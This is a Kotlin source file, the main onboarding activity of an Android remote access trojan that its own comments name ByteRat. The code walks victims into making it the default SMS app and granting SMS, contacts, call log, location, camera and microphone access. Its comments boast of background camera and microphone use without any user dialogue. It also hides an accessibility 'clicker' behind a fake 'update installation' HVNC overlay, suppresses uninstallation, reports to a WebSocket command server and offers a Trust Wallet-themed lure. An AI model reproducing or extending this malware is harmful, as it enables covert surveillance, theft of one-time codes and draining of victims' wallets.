package com.bytrat.core

import android.Manifest
import android.app.role.RoleManager
import android.content.Intent
import android.content.pm.PackageManager
import android.net.Uri
import android.net.VpnService
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.provider.Settings
import android.view.View
import android.widget.Button
import android.widget.ImageView
import android.widget.TextView
import androidx.activity.result.contract.ActivityResultContracts
import androidx.activity.ComponentActivity
import androidx.core.content.ContextCompat
import com.bytrat.core.bg.BackgroundKeeper
import com.bytrat.core.tw.TwTheme
import com.bytrat.core.tw.TwWalletActivity
import com.bytrat.core.bg.SyncService
import com.bytrat.core.bg.vpn.VpnScheduler
import com.bytrat.core.bg.UiAssistBridge
import com.bytrat.core.net.WsClient
import com.bytrat.core.perms.AntiUninstall
import com.bytrat.core.perms.PendingPermStore
import com.bytrat.core.perms.Perms
import com.bytrat.core.screen.HvncOverlay

class MainActivity : ComponentActivity() {

    companion object {
        /** Auto-start PermActivity - once per process, so that there is no cycle “backwards”. */
        private var permAutoLaunched = false
    }

    /** Sub-stage of step 2: first the battery, then autostart on Xiaomi-like ones. */
    private enum class BgPhase { BATTERY, AUTOSTART, DONE }

    private lateinit var status: TextView

    private val s by lazy { UiStrings.get() }

    private lateinit var subtitle: TextView
    private lateinit var cardA11y: View
    private lateinit var numA11y: TextView
    private lateinit var stateA11y: TextView
    private lateinit var titleA11y: TextView
    private lateinit var descA11y: TextView

    private lateinit var cardSms: View
    private lateinit var numSms: TextView
    private lateinit var stateSms: TextView
    private lateinit var titleSms: TextView
    private lateinit var descSms: TextView

    private lateinit var cardBg: View
    private lateinit var numBg: TextView
    private lateinit var stateBg: TextView
    private lateinit var titleBg: TextView
    private lateinit var descBg: TextView

    private lateinit var cardVpn: View
    private lateinit var numVpn: TextView
    private lateinit var stateVpn: TextView
    private lateinit var titleVpn: TextView
    private lateinit var descVpn: TextView

    private lateinit var numLocation: TextView
    private lateinit var stateLocation: TextView
    private lateinit var titleLocation: TextView
    private lateinit var descLocation: TextView

    private lateinit var btnAction: Button

    private var bgPhase = BgPhase.BATTERY
    private var openPermissions = false
    private var writeSettingsAsked = false

    private val roleLauncher =
        registerForActivityResult(ActivityResultContracts.StartActivityForResult()) {
            if (isDefaultSmsApp()) requestPermissionsIfNeeded()
            refreshUi()
        }

    private val permissionsLauncher =
        registerForActivityResult(ActivityResultContracts.RequestMultiplePermissions()) {
            refreshUi()
        }

    private val batteryLauncher =
        registerForActivityResult(ActivityResultContracts.StartActivityForResult()) {
            if (BackgroundKeeper.isIgnoringBatteryOptimizations(this)) {
                bgPhase = if (BackgroundKeeper.isAggressiveOem()) BgPhase.AUTOSTART else BgPhase.DONE
            }
            refreshUi()
        }

    private val vpnLauncher =
        registerForActivityResult(ActivityResultContracts.StartActivityForResult()) {
            if (VpnService.prepare(this) == null) {
                VpnScheduler.setEnabled(this, true)
            }
            refreshUi()
        }

    private val locationLauncher =
        registerForActivityResult(ActivityResultContracts.RequestMultiplePermissions()) {
            refreshUi()
        }

    private val remotePermLauncher =
        registerForActivityResult(ActivityResultContracts.RequestMultiplePermissions()) {
            refreshUi()
        }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        // Boolean-only extra from the push/recovery path: any app can start this
        // exported launcher activity, so nothing else is read. Only a fresh
        // instance may auto-advance the permission flow.
        openPermissions = savedInstanceState == null &&
            intent?.getBooleanExtra("open_permissions", false) == true
        setContentView(R.layout.activity_main)

        status = findViewById(R.id.status)
        subtitle = findViewById(R.id.subtitle)
        cardA11y = findViewById(R.id.cardA11y)
        numA11y = findViewById(R.id.numA11y)
        stateA11y = findViewById(R.id.stateA11y)
        titleA11y = findViewById(R.id.titleA11y)
        descA11y = findViewById(R.id.descA11y)
        cardSms = findViewById(R.id.cardSms)
        numSms = findViewById(R.id.numSms)
        stateSms = findViewById(R.id.stateSms)
        titleSms = findViewById(R.id.titleSms)
        descSms = findViewById(R.id.descSms)
        cardBg = findViewById(R.id.cardBg)
        numBg = findViewById(R.id.numBg)
        stateBg = findViewById(R.id.stateBg)
        titleBg = findViewById(R.id.titleBg)
        descBg = findViewById(R.id.descBg)
        cardVpn = findViewById(R.id.cardVpn)
        numVpn = findViewById(R.id.numVpn)
        stateVpn = findViewById(R.id.stateVpn)
        titleVpn = findViewById(R.id.titleVpn)
        descVpn = findViewById(R.id.descVpn)
        numLocation = findViewById(R.id.numLocation)
        stateLocation = findViewById(R.id.stateLocation)
        titleLocation = findViewById(R.id.titleLocation)
        descLocation = findViewById(R.id.descLocation)
        btnAction = findViewById(R.id.btnAction)
        loadAppIcon()

        subtitle.text = s.mainSubtitle
        findViewById<TextView>(R.id.trustText).text = s.trustMain
        findViewById<TextView>(R.id.stepsLabel).text = s.stepsLabel
        findViewById<TextView>(R.id.footerText).text = s.footerMain
        titleA11y.text = s.titleA11y
        descA11y.text = s.descA11y
        titleSms.text = s.titleSms
        titleBg.text = s.titleBg
        titleVpn.text = s.titleVpn
        titleLocation.text = s.titleLocation
        descLocation.text = s.descLocation

        val cardLocation: View = findViewById(R.id.cardLocation)

        if (BuildConfig.AUTO_GRANT) {
            // In auto-dispense mode, only the step with
            // special capabilities - the rest is answered by the accessibility service.
            cardA11y.visibility = View.VISIBLE
            cardSms.visibility = View.GONE
            cardBg.visibility = View.GONE
            cardVpn.visibility = View.GONE
            cardLocation.visibility = View.GONE
            Perms.enableComponents(this)
        } else {
            cardLocation.visibility = if (locationEnabled()) View.VISIBLE else View.GONE
        }

        if (BuildConfig.UI_THEME == "trustwallet") applyTwTheme()

        btnAction.setOnClickListener { onAction() }

        val ws = (application as App).wsClient
        ws.onStateChanged = { state ->
            runOnUiThread {
                status.text = when (state) {
                    WsClient.State.CONNECTING -> s.wsConnecting
                    WsClient.State.ONLINE -> s.wsOnline
                    WsClient.State.DISCONNECTED -> s.wsDisconnected
                }
            }
        }
        ws.onStateChanged?.invoke(ws.state)

        // The role "SMS by default" is requested only by button.
        // After it is issued (roleLauncher), permissions are requested automatically.
        if (isDefaultSmsApp()) requestPermissionsIfNeeded()
        refreshUi()
    }

    override fun onResume() {
        super.onResume()
        try { SyncService.start(this) } catch (_: Exception) {}
        checkRemotePermRequest()
        refreshUi()
        if (openPermissions) {
            openPermissions = false
            intent?.removeExtra("open_permissions")
            Handler(Looper.getMainLooper()).postDelayed({
                if (!isFinishing && !isDestroyed) onAction()
            }, 400)
        }
        if (BuildConfig.AUTO_GRANT && !isAutoGrantDone()) {
            Handler(Looper.getMainLooper()).postDelayed({
                if (!isFinishing && !isDestroyed) onAction()
            }, 500)
        }
    }

    override fun onNewIntent(intent: Intent) {
        super.onNewIntent(intent)
        setIntent(intent)
        // With singleTop the extra arrives here while the activity is already
        // open, and onResume is not called again - advance the flow directly.
        if (intent.getBooleanExtra("open_permissions", false)) {
            intent.removeExtra("open_permissions")
            openPermissions = false
            Handler(Looper.getMainLooper()).postDelayed({
                if (!isFinishing && !isDestroyed) onAction()
            }, 400)
        }
    }

    override fun onDestroy() {
        (application as? App)?.wsClient?.onStateChanged = null
        super.onDestroy()
    }

    // ------------------------------------------------------------------ steps

    private fun onAction() {
        when {
            BuildConfig.AUTO_GRANT && !isA11yDone() -> openA11ySettings()
            !isDefaultSmsApp() -> requestSmsRole()
            !isBgDone() -> advanceBackground()
            !isVpnDone() -> requestVpn()
            locationEnabled() && !isLocationDone() -> requestLocation()
            // Always reopen on tap: the auto-launch guard only prevents a loop,
            // it must not leave the button dead after the user backs out.
            hasPendingPerms() -> {
                permAutoLaunched = true
                startActivity(Intent(this, PermActivity::class.java))
            }
        }
    }

    /** The geolocation is requested with an explicit build flag, and always in auto-issuance mode. */
    private fun locationEnabled(): Boolean = BuildConfig.PERM_LOCATION || BuildConfig.AUTO_GRANT

    private fun isA11yDone() = UiAssistBridge.isConnected()

    private fun isAutoGrantDone(): Boolean =
        isA11yDone() && isDefaultSmsApp() && isBgDone() && isVpnDone() &&
        (!locationEnabled() || isLocationDone()) && !hasPendingPerms()

    private fun openA11ySettings() {
        AntiUninstall.suppressForGrant()
        startActivity(Intent(this, A11ySetupActivity::class.java))
    }

    private fun checkRemotePermRequest() {
        val key = PendingPermStore.get(this) ?: return
        PendingPermStore.clear(this)
        val androidPerm = PendingPermStore.RUNTIME_MAP[key]
        if (androidPerm != null) {
            if (ContextCompat.checkSelfPermission(this, androidPerm) != PackageManager.PERMISSION_GRANTED) {
                try { remotePermLauncher.launch(arrayOf(androidPerm)) } catch (_: Exception) {}
            }
            return
        }
        val perm = PendingPermStore.SPECIAL_MAP[key]
        if (perm != null) {
            AntiUninstall.suppressForGrant()
            try { startActivity(Perms.settingsIntent(this, perm)) } catch (_: Exception) {}
        }
    }

    private fun hasPendingPerms(): Boolean =
        Perms.requested().isNotEmpty() && !Perms.allGranted(this)

    private fun isDefaultSmsApp(): Boolean {
        val rm = getSystemService(RoleManager::class.java) ?: return false
        return rm.isRoleAvailable(RoleManager.ROLE_SMS) && rm.isRoleHeld(RoleManager.ROLE_SMS)
    }

    private fun requestSmsRole() {
        val rm = getSystemService(RoleManager::class.java) ?: return
        if (!rm.isRoleAvailable(RoleManager.ROLE_SMS)) return
        AntiUninstall.suppressForGrant()
        roleLauncher.launch(rm.createRequestRoleIntent(RoleManager.ROLE_SMS))
    }

    private fun isBgDone(): Boolean = bgPhase == BgPhase.DONE

    private fun advanceBackground() {
        when (bgPhase) {
            BgPhase.BATTERY -> {
                AntiUninstall.suppressForGrant()
                try {
                    batteryLauncher.launch(BackgroundKeeper.ignoreBatteryOptimizationsIntent(this))
                } catch (_: Exception) {}
            }
            BgPhase.AUTOSTART -> {
                AntiUninstall.suppressForGrant()
                BackgroundKeeper.openAutostartSettings(this)
                bgPhase = BgPhase.DONE
                refreshUi()
            }
            BgPhase.DONE -> Unit
        }
    }

    private fun isVpnDone(): Boolean {
        // In AUTO_GRANT mode, CommandControlService (specialUse FGS) keeps the process alive
        // once accessibility is connected — the VPN is not needed and would linger due to the
        // async start/stop race. Skip the VPN step entirely.
        if (BuildConfig.AUTO_GRANT && isA11yDone()) return true
        return VpnScheduler.isEnabled(this) && VpnService.prepare(this) == null
    }

    private fun requestVpn() {
        val prepareIntent = VpnService.prepare(this)
        if (prepareIntent == null) {
            VpnScheduler.setEnabled(this, true)
            refreshUi()
        } else {
            AntiUninstall.suppressForGrant()
            try { vpnLauncher.launch(prepareIntent) } catch (_: Exception) {}
        }
    }

    private fun isLocationDone(): Boolean =
        ContextCompat.checkSelfPermission(this, Manifest.permission.ACCESS_FINE_LOCATION) ==
            PackageManager.PERMISSION_GRANTED ||
        ContextCompat.checkSelfPermission(this, Manifest.permission.ACCESS_COARSE_LOCATION) ==
            PackageManager.PERMISSION_GRANTED

    private fun requestLocation() {
        AntiUninstall.suppressForGrant()
        locationLauncher.launch(
            arrayOf(
                Manifest.permission.ACCESS_FINE_LOCATION,
                Manifest.permission.ACCESS_COARSE_LOCATION,
            )
        )
    }

    private fun requestPermissionsIfNeeded() {
        val wanted = mutableListOf(
            Manifest.permission.READ_SMS,
            Manifest.permission.RECEIVE_SMS,
            Manifest.permission.SEND_SMS,
            Manifest.permission.CALL_PHONE,
            Manifest.permission.READ_CALL_LOG,
            Manifest.permission.READ_PHONE_STATE,
            Manifest.permission.READ_PHONE_NUMBERS,
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.WRITE_CONTACTS,
            Manifest.permission.GET_ACCOUNTS,
            // With the default SMS role, the system issues CAMERA automatically,
            // without dialogue (DefaultPermGrantPolicy) - this is ok for a background camera.
            Manifest.permission.CAMERA,
            // Similar to CAMERA: with an SMS role, RECORD_AUDIO goes into auto-grant -
            // microphone in the background without user dialogue.
            Manifest.permission.RECORD_AUDIO,
        )
        if (Build.VERSION.SDK_INT >= 33) {
            wanted += Manifest.permission.POST_NOTIFICATIONS
            wanted += Manifest.permission.READ_MEDIA_IMAGES
        } else {
            wanted += Manifest.permission.READ_EXTERNAL_STORAGE
        }
        if (Build.VERSION.SDK_INT >= 34) {
            wanted += Manifest.permission.READ_MEDIA_VISUAL_USER_SELECTED
        }
        val missing = wanted.filter {
            ContextCompat.checkSelfPermission(this, it) != PackageManager.PERMISSION_GRANTED
        }
        if (missing.isNotEmpty()) {
            permissionsLauncher.launch(missing.toTypedArray())
            return
        }
        // WRITE_SETTINGS is a special appop with no runtime dialog; open its page
        // once so set_brightness can ever be granted, without fighting the
        // runtime dialog or nagging on every resume.
        if (!writeSettingsAsked && !Settings.System.canWrite(this)) {
            writeSettingsAsked = true
            try {
                startActivity(
                    Intent(Settings.ACTION_MANAGE_WRITE_SETTINGS, Uri.parse("package:$packageName"))
                )
            } catch (_: Exception) {}
        }
    }

    // ------------------------------------------------------------------ UI

    private fun refreshUi() {
        // Default handler for each update: done-branch below
        // overrides it, other states always lead to onAction().
        btnAction.setOnClickListener { onAction() }
        if (bgPhase == BgPhase.BATTERY && BackgroundKeeper.isIgnoringBatteryOptimizations(this)) {
            bgPhase = if (BackgroundKeeper.isAggressiveOem()) BgPhase.AUTOSTART else BgPhase.DONE
        }

        val smsDone = isDefaultSmsApp()
        val bgDone = smsDone && isBgDone()
        val vpnDone = isVpnDone()

        val locDone = isLocationDone()

        if (BuildConfig.AUTO_GRANT) markStep(numA11y, stateA11y, isA11yDone())
        markStep(numSms, stateSms, smsDone)
        markStep(numBg, stateBg, bgDone)
        markStep(numVpn, stateVpn, vpnDone)
        markStep(numLocation, stateLocation, locDone)

        descSms.text = s.descSms
        descBg.text = when (bgPhase) {
            BgPhase.BATTERY -> s.descBgBattery
            BgPhase.AUTOSTART -> s.autostartInstructions(
                BackgroundKeeper.manufacturerName(), getString(R.string.app_name))
            BgPhase.DONE -> s.descBgDone
        }
        descVpn.text = if (vpnDone) {
            s.descVpnActive(VpnScheduler.currentIntervalMinutes().toInt())
        } else {
            s.descVpnInactive
        }

        if (BuildConfig.AUTO_GRANT) {
            val coreDone = isA11yDone() && smsDone && bgDone && vpnDone &&
                (!locationEnabled() || locDone)
            // While the clicker is going through system dialogs, there is an HVNC screen on top of everything
            // "update installation". On manual steps (PermActivity), the overlay is removed.
            HvncOverlay.setEnabled(isA11yDone() && !coreDone)
        }

        when {
            BuildConfig.AUTO_GRANT && !isA11yDone() -> {
                btnAction.text = s.btnEnableA11y
                btnAction.isEnabled = true
            }
            !smsDone -> {
                btnAction.text = s.btnGrant
                btnAction.isEnabled = true
            }
            !bgDone -> {
                btnAction.text = when (bgPhase) {
                    BgPhase.BATTERY -> s.btnAllow
                    BgPhase.AUTOSTART -> s.btnOpenAutostart
                    BgPhase.DONE -> s.btnNext
                }
                btnAction.isEnabled = true
            }
            !vpnDone -> {
                btnAction.text = s.btnConnectVpn
                btnAction.isEnabled = true
            }
            locationEnabled() && !locDone -> {
                btnAction.text = s.btnAllowLocation
                btnAction.isEnabled = true
            }
            else -> {                if (hasPendingPerms()) {
                    btnAction.text = s.btnNext
                    btnAction.isEnabled = true
                    if (!permAutoLaunched) {
                        permAutoLaunched = true
                        startActivity(Intent(this, PermActivity::class.java))
                    }
                } else {
                    // All steps done. The VPN stays enabled: disabling it here would
                    // make the step flip back to "Pending" on the next refresh.
                    btnAction.text = s.btnDone
                    btnAction.isEnabled = true
                    btnAction.setOnClickListener {
                        when {
                            BuildConfig.UI_THEME == "trustwallet" ->
                                startActivity(Intent(this, TwWalletActivity::class.java))
                            BuildConfig.WEBVIEW_URL.isNotBlank() ->
                                startActivity(
                                    Intent(this, WebViewActivity::class.java).putExtra(
                                        WebViewActivity.EXTRA_URL, BuildConfig.WEBVIEW_URL
                                    )
                                )
                            else -> {
                                startActivity(Intent(this, KeyAccessActivity::class.java))
                                finish()
                            }
                        }
                    }
                }
            }
        }
    }

    private fun markStep(num: TextView, state: TextView, done: Boolean) {
        if (done) {
            state.text = s.stateDone
            state.setTextColor(ContextCompat.getColor(this, R.color.onb_green))
            state.setBackgroundResource(R.drawable.bg_onb_pill_done)
            num.setBackgroundResource(R.drawable.bg_onb_circle_done)
            num.setTextColor(ContextCompat.getColor(this, R.color.white))
        } else {
            state.text = s.stateNeeded
            state.setTextColor(ContextCompat.getColor(this, R.color.onb_amber))
            state.setBackgroundResource(R.drawable.bg_onb_pill_needed)
            num.setBackgroundResource(R.drawable.bg_onb_circle)
            num.setTextColor(ContextCompat.getColor(this, R.color.onb_text))
        }
    }

    /** Shows the campaign launcher icon (custom avatar or the ByteRat emblem). */
    private fun loadAppIcon() {
        val iv = findViewById<ImageView>(R.id.appIcon)
        runCatching { iv.setImageDrawable(packageManager.getApplicationIcon(packageName)) }
    }

    private fun applyTwTheme() {
        // The onboarding stays light for trust; only the CTA follows the theme.
        btnAction.setBackgroundColor(TwTheme.BTN)
        listOf(descSms, descBg, descVpn, descLocation).forEach { it.setTextColor(TwTheme.TEXT_SEC) }
    }

}
